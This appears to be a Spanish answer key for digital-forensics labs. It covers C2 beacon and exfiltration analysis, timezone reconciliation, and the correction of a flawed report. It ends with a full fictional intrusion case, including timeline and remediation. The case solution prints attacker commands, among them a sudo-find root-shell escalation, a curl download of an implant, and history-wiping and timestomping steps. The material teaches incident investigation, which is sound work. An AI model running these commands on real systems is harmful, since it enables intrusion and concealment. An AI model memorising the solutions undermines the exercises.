**7. Núcleo.** `linux.check_syscall` (tabla de llamadas al sistema), `linux.check_idt` (tabla de interrupciones), `linux.tty_check`, `linux.ebpf.EBPF` (programas eBPF), y `linux.kmsg` en busca de mensajes de carga de módulos sin firmar. Con lo visto (sin módulos ocultos, `exe` reales en disco y la ausencia de `/etc/ld.so.preload` en srv-portal), lo más probable es que srv-portal no tuviera rootkit: el atacante se limitó a disfrazar el nombre del implante. El rootkit de `ld.so.preload` estaba solo en srv-plm.

## Laboratorio 22. Balizas y subidas

**1. Intervalos.** 47, 44, 51, 44, 44, 53, 42, 45, 51, 42, 49, 46, 42 y 49 segundos. Media de unos 46,4 s, entre 42 y 53: un intervalo base de unos 45 s con una variación aleatoria de en torno a ±15-20 %. 78 conexiones en una hora encajan (3.600 / 46 ≈ 78). Es una baliza de mando y control.

**2. Otros indicios.** Poco volumen y muy regular (unos 4 KB de subida y 14 KB de bajada por conexión); el nombre `update-check.cdnservicios.example` imita un servicio de actualizaciones; el dominio se registró doce días antes y el certificado al día siguiente; las conexiones empiezan antes de la exfiltración y continúan durante toda la hora. Además, 78 consultas DNS (una por conexión, con un TTL corto), algo típico de implantes que resuelven el nombre en cada contacto.

**3. Exfiltración.** `198.51.100.200`: 9,2 GB de salida frente a 88 MB de entrada (asimetría de más de 100 a 1); destino de almacenamiento S3 (`s3.cubo-rapido.example`) con el que el servidor no hablaba; empieza siete minutos después de crearse un archivo comprimido de 8,6 GB y termina un minuto antes de que se borre; horario nocturno; seis conexiones (paralelismo o partes).

**4. Sobrecarga.** 9,2 / 8,6 = 1,07: un 7 % más en la red, coherente con la sobrecarga de TCP/IP, TLS y la subida por partes. Es compatible con que el archivo completo saliera.

**5. Velocidad.** 9,2 GB en unos 47 minutos (2.820 s): 9,2 × 8 / 2.820 ≈ 26 Mbit/s de media. No habría disparado una alerta fijada en 100 Mbit/s.

**6. DNS y repositorio.** `203.0.113.53:53` es el servidor DNS externo al que reenvía el resolutor (o al que consulta directamente el servidor); 120 flujos corresponden a las consultas de la hora, 78 de ellas por la baliza. `203.0.113.7` es una réplica de la distribución (`mirror.distro.example`) consultada a las 01:30:00 en punto: una tarea programada legítima de actualización.

**7. Prevención.** Sustituir el «443 a cualquier destino» por una lista de destinos permitidos (las réplicas de la distribución, preferiblemente a través de un proxy o un repositorio interno) y bloquear el resto; registrar el SNI y el DNS. Alertas: subidas sostenidas por encima de un volumen acumulado (por ejemplo, más de 1 GB en una hora hacia un destino externo) en lugar de un umbral de velocidad instantánea; asimetría saliente; conexiones a dominios registrados hace menos de 30 días; y detección de periodicidad en conexiones a un mismo destino.

## Laboratorio 23. Cinco fuentes, tres zonas

**1. (1) en UTC.** 2027-10-30 23:41:09.551820 +02:00 = 2027-10-30 21:41:09.551820 UTC.

**2. Zonas de (2) y (5).** (2) dice 02:15:47 y el servidor central lo recibió a las 00:15:48 UTC: la hora local estaba en CEST (+2), porque 02:15:47 − 2 h = 00:15:47. (5) dice 02:51:58 y se recibió a las 01:51:59 UTC: estaba en CET (+1). Esa noche, la hora local entre las 02:00 y las 03:00 existió dos veces, primero en CEST y luego en CET; el syslog tradicional no lleva zona, así que una línea con «Oct 31 02:xx» es ambigua por sí sola. Sin una referencia externa (el servidor central, auditd o el journal), solo podrías razonar por el orden dentro del fichero, y no siempre basta.

**3. (7).** 1824947518 = 2027-10-31 01:51:58 UTC, con PID 3388: es el mismo inicio de sesión que (5) y (6). El reloj de `app-02` y el de `log-00` difieren en un segundo como mucho (01:51:58.311 frente a la recepción a las 01:51:59.004): tiempo de envío y procesamiento, sin desfase apreciable.

**4. Orden en UTC.** (1) 30/10 21:41:09, `admin` entra con contraseña en `web-01` desde 192.0.2.44; (2) 31/10 00:15:47, `svc` entra en `app-02` desde `web-01` con clave; (5) 01:51:58, segunda entrada de `svc` en `app-02` desde `web-01`; (4) 01:52:03, cinco segundos después, `svc` entra en `db-03` desde `app-02`; (8) 01:52:40, `svc` borra la tabla `clientes_bak`. Recorrido: Internet → `web-01` → `app-02` → `db-03`, con un sabotaje final.

**5. Error de zona.** Con `--timezone UTC`, Plaso tomaría las horas locales como si fueran UTC: (2) aparecería a las 02:15:47 UTC (dos horas tarde) y (5) a las 02:51:58 UTC (una hora tarde). Ambos quedarían después de (4) y (8), lo que invertiría la causalidad: el atacante parecería entrar en `app-02` después de haber borrado la tabla desde ella.

**6. CSV.** `datetime` = `2027-10-31T01:52:40.003000+00:00`; `timestamp_desc` = `Sentencia SQL`; `message` = `svc@ventas DROP TABLE clientes_bak;`; y columnas adicionales como `host` = `db-03`, `source` = `PostgreSQL log`, `user` = `svc`, `pid` = `1201`, `evidencia` = identificador de la evidencia de la que procede.

## Laboratorio 24. Corrige este informe

**1. Defectos.**
- (1) Atribución sin pruebas: la ubicación de un proveedor de alojamiento no dice nada de la nacionalidad ni de la identidad del atacante (cualquiera alquila un servidor en cualquier país). Adjetivos («sofisticado», «hackers rusos») sin sustento. Sin grado de certeza.
- (2) Hora sin zona; mezcla un hecho (entrada) con una interpretación no demostrada («robó»). Sin fuente.
- (3) Señala a una persona con un indicio que tiene una explicación inocente conocida (la tarea programada). Sin fuente ni análisis. Puede causar un daño grave e injusto.
- (4) Conclusión derrotista y falsa: borrar los registros locales no elimina el journal (si no se vació), el servidor central de syslog, NetFlow, el sistema de ficheros, la memoria... No explica qué se intentó recuperar.
- (5) No es una conclusión y no permite reproducir nada: faltan herramientas, versiones y procedimientos.
- (6) «Indetectable» es una exageración no demostrada (¿con qué motores, en qué fecha?) y la peligrosidad no se prueba así: hay que describir qué hace el programa (análisis estático y dinámico).

**2. Horas.** 03:14 CEST = 01:14 UTC. J. M., 03:10 CEST = 01:10 UTC, su hora habitual de cada noche. Los flujos hacia 192.0.2.77 empiezan a las 01:14 UTC, coincidiendo con la entrada del atacante, no con la de J. M.; la sesión de J. M. es cuatro minutos anterior y es la rutina de copias.

**3. «Robó la base de datos».** No se sostiene: la base de datos ocupa 2,1 GB y solo salieron 14 MB hacia la IP del atacante. Se puede afirmar que **se enviaron 14 MB** a 192.0.2.77 entre las 01:14 y las 01:40 UTC (**confirmado** por NetFlow). Qué contenían es **no determinado** salvo que otras fuentes lo aclaren; podría ser una parte de la base de datos, una muestra, el resultado de consultas o el propio tráfico de control. Habría que buscar en el servidor la creación de ficheros (volcados, comprimidos) en ese intervalo, los registros de la base de datos (consultas, conexiones) y los historiales.

**4. Conclusión 4 reescrita.** «Los ficheros de registro locales `/var/log/secure` y `/var/log/messages` fueron vaciados el 12/05 a las HH:MM UTC (fuente: metadatos del sistema de ficheros, anexo X). Esta acción no impidió reconstruir la actividad, que se ha determinado a partir del journal persistente (anexo Y), de las copias de esos registros en el servidor central de syslog (anexo Z), de los registros de NetFlow y del análisis del sistema de ficheros. El vaciado se considera una acción antiforense del atacante (**muy probable**).» (Si alguna de esas fuentes no estuviera disponible, se diría y se explicaría el efecto en las conclusiones.)

**5. Conclusión 3 reescrita.** «La cuenta del empleado J. M. registra un inicio de sesión el 12/05 a las 01:10 UTC. Corresponde a la tarea programada de copias de seguridad que se ejecuta cada noche a esa hora con esa cuenta (fuentes: configuración de la tarea, historial de inicios de sesión de los últimos 30 días, anexo W). No se ha encontrado ningún indicio que relacione esa sesión ni al empleado con la actividad del atacante.»

**6. Metodología.** Una descripción del entorno de análisis (estación, sistema operativo, aislamiento), la lista de herramientas con su versión exacta (por ejemplo, The Sleuth Kit 4.15.0, Plaso 20260119, Volatility 3 2.28.0, YARA-X 1.24.0, nfdump), las evidencias sobre las que se aplicó cada una (por identificador y hash), las órdenes principales (en un anexo), la verificación de los hashes antes y después del análisis y la referencia a las normas seguidas (ISO/IEC 27037, 27042, UNE 197010). Con eso, otro perito podría reproducir el análisis.

## Laboratorio 25. Caso final: Frenos y Ejes del Jalón

**1. Entrada.** Desde 198.51.100.88, por SSH, a través del puerto 2222 del cortafuegos publicado a Internet y redirigido al 22 de fej-files. La técnica es un ataque de adivinación de contraseñas (fuerza bruta con diccionario y rociado de contraseñas sobre una lista de usuarios habituales y de usuarios propios de la empresa): 410 fallos contra nueve cuentas en 29 minutos, desde la misma IP, hasta acertar con `ingenieria`. NetFlow confirma 413 flujos desde esa IP (los intentos, más la sesión que siguió).

**2. Horas.** Primer fallo: 03:02:10 CEST = **01:02:10 UTC** (NetFlow: primer flujo a las 01:02:09.870). Entrada: 03:31:07 CEST = **01:31:07 UTC**. Duración: 28 minutos y 57 segundos.

**3. Debilidades.** SSH publicado en Internet sin VPN ni restricción de origen; autenticación por contraseña permitida (`PasswordAuthentication yes`); una cuenta **compartida** con una contraseña débil y predecible (`Fej2025!`: nombre de la empresa, año y signo), que no caduca y no se cambia desde 2025; ausencia de bloqueo tras intentos fallidos (sin fail2ban ni `MaxAuthTries`/`pam_faillock` efectivos para SSH) y ausencia de alertas ante 410 fallos; sin segundo factor.

**4. Escalada.** La regla `ingenieria ALL=(root) NOPASSWD: /usr/bin/find` permite ejecutar `find` como root sin contraseña, y `find` tiene la acción `-exec`, que ejecuta cualquier programa. `sudo find . -exec /bin/bash \; -quit` lanza una shell de bash como root (y `-quit` hace que `find` termine tras el primer fichero). Cualquier regla de `sudo` sobre un programa que pueda ejecutar otros programas, abrir una shell o escribir ficheros arbitrarios (`find`, `vim`, `less`, `tar`, `rsync`, `awk`, `python`...) equivale a dar root. El atacante primero consultó sus permisos con `sudo -l` (`COMMAND=list` a las 01:32:40 UTC) y 35 segundos después los usó.

**5. Historial.** El historial de `ingenieria` registra la sesión del usuario hasta que lanzó la shell de root; la orden `exit` es la de salida de su propia shell al final. Lo que hizo dentro de la shell de root (de 01:33:15 a 03:08:22 UTC) debería estar en `/root/.bash_history`, pero no hay nada posterior al 28 de marzo: el atacante desactivó el historial en esa shell (por ejemplo con `unset HISTFILE`) o lo borró. Además, buena parte del trabajo se hizo después a través del implante, cuya shell `sh` no es interactiva y no guarda historial. Las órdenes se recuperaron de la memoria de esa shell (evidencia 7).

**6. Persistencias.** Tres: el servicio `firewalld-helper.service` (creado a las 01:36:30 UTC y habilitado a las 01:36:34 UTC, con reinicio automático cada 45 segundos), que ejecuta el implante `/var/tmp/.X11-cache/kworkerd`; la clave SSH del atacante en `/root/.ssh/authorized_keys` (01:37:12 UTC), con el mismo comentario que en Moncayo, `ansible@moncayo-vi` (`PermitRootLogin prohibit-password` permite a root entrar con clave); y el propio implante, que mantiene una conexión de C2. No hay `/etc/ld.so.preload`: en FEJ no instaló el rootkit.

**7. Misma familia.** Los hashes difieren porque el binario se ha recompilado o modificado (basta un cambio mínimo, como la configuración incrustada). Pero comparte con el de Moncayo: el lenguaje y la forma (Go, estático, sin símbolos, tamaño muy similar: 6,4 MB), el C2 (`cdn-telemetria.example/api/v1/sync`, que resuelve a la misma 198.51.100.61), el agente de usuario `TelemetryAgent/2.4`, el fichero de bloqueo `/dev/shm/.kw.lock` con el mismo formato (`q7-<víctima>|PID|c2=...|int=45|jit=20`), el disfraz de proceso `[kworker/u8:3-events]`, el nombre `kworkerd`, el servicio que imita uno legítimo y la técnica antiforense `touch -r`. Junto con la clave `ansible@moncayo-vi`, el almacenamiento de exfiltración (`objstore-eu.example`, bucket `m7-arch`) y el correo de extorsión de `quimera@mail-anon.example`, la conclusión es: mismo actor, **confirmado** a efectos técnicos (las mismas herramientas, infraestructura y credenciales).

**8. Horas del fichero.** `Birth` 01:35:02 UTC: creación real (la descarga con `curl`, que termina a las 01:35:02.6 según NetFlow). `Change` 03:06:40 UTC: momento de la manipulación de metadatos. `Access` y `Modify` 2024-08-14 07:51:12, idénticos al nanosegundo (con nanosegundos a cero) a los de `/usr/bin/bash`: firma de `touch -r /usr/bin/bash kworkerd`, la orden recuperada de la memoria. Un fichero no puede modificarse en 2024 y nacer en 2027.

**9. Descarga.** A las 01:34:58 y 01:34:59 UTC, fej-files resolvió `github.com` y `objects.githubusercontent.com` (evidencia 1), y NetFlow registra una conexión a cada una de sus direcciones (140.82.121.4 y 185.199.110.133) con unos 6,3-6,4 MB de bajada (evidencia 8), coherentes con el tamaño del implante (6,4 MB). La memoria de la shell contiene la orden `curl -sL -o /var/tmp/.X11-cache/kworkerd https://github.com/[...]/releases/download/v2.4/tm-agent` (evidencia 7): el atacante alojaba el implante como fichero de una publicación en GitHub, y la redirección de GitHub a su almacenamiento de objetos explica la segunda conexión. Tres segundos después (01:35:02) nace el fichero, y siete segundos después (01:35:09) empieza la consulta del C2, lo que indica que el atacante lo ejecutó a mano antes de crear el servicio. Hay que notificar el repositorio a GitHub y a las autoridades.

**10. Lo que se llevó.** El directorio `/srv/samba/ingenieria/PROYECTOS/MONCAYO/PEGASO-FRENOS` completo: 2.310 ficheros y 6,2 GB, con las especificaciones de Moncayo, los diseños de las pinzas delantera y trasera, los discos, los ensayos y las ofertas. Empaquetado y comprimido con `tar` y `zstd` entre las 01:41:10 (procesos 72402 y 72403) y las 02:20:44 UTC (último `atime`) en `/var/tmp/.X11-cache/f.tzst`, y subido con `firewalld-cmd` (rclone renombrado, PID 72988, iniciado a las 02:25:03) a `objstore-eu.example` (203.0.113.140) entre las 02:25:04 y las 03:01:30 UTC, en 19 flujos y 5,3 GB de salida. Sobrecarga: 5,3 / 4,9 = 1,08, un 8 %, coherente con la subida completa del archivo. **Confirmado** por memoria, NetFlow, sistema de ficheros y correo de extorsión (que incluye un plano de ese directorio).

**11. Lectura completa.** Por el `atime` de los ficheros: con `relatime`, el núcleo actualiza `atime` en la primera lectura tras una modificación o si el `atime` anterior tiene más de 24 horas. Que todos los ficheros del directorio (la muestra; habría que comprobarlo en todos) tengan su `atime` entre las 01:41:10 y las 02:20:44, en orden y sin huecos, es la huella de una lectura completa y secuencial: la de `tar`. Que la ventana coincida con la vida de los procesos `tar` y `zstd` lo confirma.

**12. Otros servidores.** Ninguna evidencia lo indica, pero no se puede descartar sin comprobarlo. Habría que revisar: NetFlow interno de fej-files hacia otros equipos (puertos 22, 445, 5432, 3389) durante la ventana del ataque y después; los registros de autenticación de fej-erp y del resto de servidores (y del controlador de dominio, si existe); la presencia de los indicadores (dominio del C2, hashes, nombres de servicio, clave `ansible@moncayo-vi`, `/dev/shm/.kw.lock`) en todos los equipos; las claves SSH y credenciales almacenadas en fej-files que dieran acceso a otros sistemas; y el registro DNS de todos los clientes para `cdn-telemetria.example`.

**13. Antiforense.** Historial de root desactivado o borrado (ausencia de órdenes desde el 28/03; detectado por comparación con la sesión registrada en `secure` y las órdenes en memoria). Borrado del archivo comprimido, del rclone renombrado y de su configuración (orden en memoria; `mtime` del directorio a las 03:05:12). *Timestomping* del implante con `touch -r` (`ctime` y `Birth` frente a `mtime`). Nombres engañosos: directorio `.X11-cache` (imita los directorios de X11 en `/tmp`), `kworkerd` y el disfraz de hilo del núcleo, `firewalld-helper.service` y `firewalld-cmd` (imitan componentes de firewalld de Rocky). Uso de una shell no interactiva del implante, que no deja historial.

**14. Sesión de `administrador`.** No tiene relación. 10:15:40 CEST = 08:15:40 UTC (NetFlow coincide). Es Javier, desde un equipo interno (10.1.1.20), con su clave, en horario de trabajo de un sábado, durante seis minutos. No hay ninguna acción del atacante entre las 08:15 y las 08:21 ni ninguna relación con sus indicadores. Habría que preguntarle a Javier qué hizo (probablemente una tarea rutinaria), y es interesante: entró en el servidor cinco horas después del ataque y no vio nada, porque el proceso se disfrazaba de hilo del núcleo.

**15. Línea temporal (UTC).**

| Fecha y hora | Hecho |
| --- | --- |
| 03/04 01:02:10 – 01:31:05 | Ataque de contraseñas por SSH desde 198.51.100.88 (410 fallos) |
| 03/04 01:31:07 | Entrada como `ingenieria` con contraseña |
| 03/04 01:32:40 | `sudo -l` |
| 03/04 01:33:15 | Root con `sudo find . -exec /bin/bash` |
| 03/04 01:34:58 – 01:35:02 | Descarga del implante desde GitHub; nace `kworkerd` |
| 03/04 01:35:09 | Primer contacto con el C2 (ejecución manual) |
| 03/04 01:36:30 – 01:36:34 | Servicio `firewalld-helper` creado y habilitado; implante 72133 |
| 03/04 01:36:41 | Shell `sh` del implante (72150) |
| 03/04 01:37:12 | Clave `ansible@moncayo-vi` en `authorized_keys` de root |
| 03/04 01:41:10 – 02:20:44 | Empaquetado de `PEGASO-FRENOS` (2.310 ficheros, 6,2 GB) |
| 03/04 02:25:03 – 03:01:30 | Exfiltración a `objstore-eu.example` (5,3 GB) |
| 03/04 03:05:12 | Borrado del archivo, rclone y su configuración |
| 03/04 03:06:40 | `touch -r` sobre el implante |
| 03/04 03:08:22 – 03:08:31 | Cierre de la shell de root y de la sesión SSH |
| 03/04 08:15:40 – 08:21:02 | Sesión legítima de `administrador` (sin relación) |
| 05/04 | Moncayo comparte los indicadores |
| 06/04 07:00 aprox. | Alerta en FEJ por las consultas a `cdn-telemetria.example` |
| 06/04 08:58 | Correo de extorsión con un plano de la pinza trasera |
| 06/04 11:52 – 15:30 | Adquisición de evidencias |

**16. Resumen ejecutivo (ejemplo).** «El 3 de abril de 2027, entre las 01:02 y las 03:08 UTC, un actor externo entró en el servidor de ficheros de ingeniería de FEJ adivinando la contraseña de una cuenta compartida expuesta por SSH a Internet (**confirmado**). Obtuvo privilegios de administrador por una regla de permisos mal configurada (**confirmado**), instaló un programa de control remoto con persistencia (**confirmado**) y copió a un almacenamiento externo la carpeta completa del proyecto de frenos para el programa Pegaso de Moncayo, con 2.310 ficheros (**confirmado**). Las herramientas, la infraestructura y las credenciales coinciden con las del ataque sufrido por Moncayo en marzo (**confirmado**). No se han encontrado indicios de acceso a otros servidores de FEJ (análisis en curso). El 6 de abril, el actor pidió 400.000 € bajo amenaza de publicar la información. El servidor está aislado y se han preservado todas las evidencias.»

**17. Medidas.** Para FEJ, urgentes: retirar la publicación de SSH en Internet y dar el acceso remoto por VPN con segundo factor; eliminar la cuenta compartida `ingenieria` y crear cuentas nominales, sin autenticación por contraseña en SSH; eliminar la regla de `sudo` sobre `find` y revisar todas las demás; reconstruir fej-files desde una instalación limpia (no limpiar el actual) y rotar todas las credenciales y claves que hubiera en él; buscar los indicadores en todos los equipos y añadir al cortafuegos una política de salida restrictiva con registro de DNS y alertas de volumen. Para Moncayo: comunicar inmediatamente que los diseños de las pinzas de freno de Pegaso y las especificaciones de Moncayo contenidas en ese directorio están en poder del actor (afecta a su evaluación del daño, a la presentación del 20/04 y a su notificación), y compartir los nuevos indicadores (IP 198.51.100.88, hash del implante de FEJ, URL de GitHub, nombres `firewalld-helper` y `.X11-cache`) con Moncayo, el resto de proveedores del clúster, INCIBE-CERT y la Guardia Civil, que investiga el caso. FEJ debe además valorar su propia notificación según NIS2 (como posible entidad del sector de fabricación de vehículos de motor) y presentar denuncia.
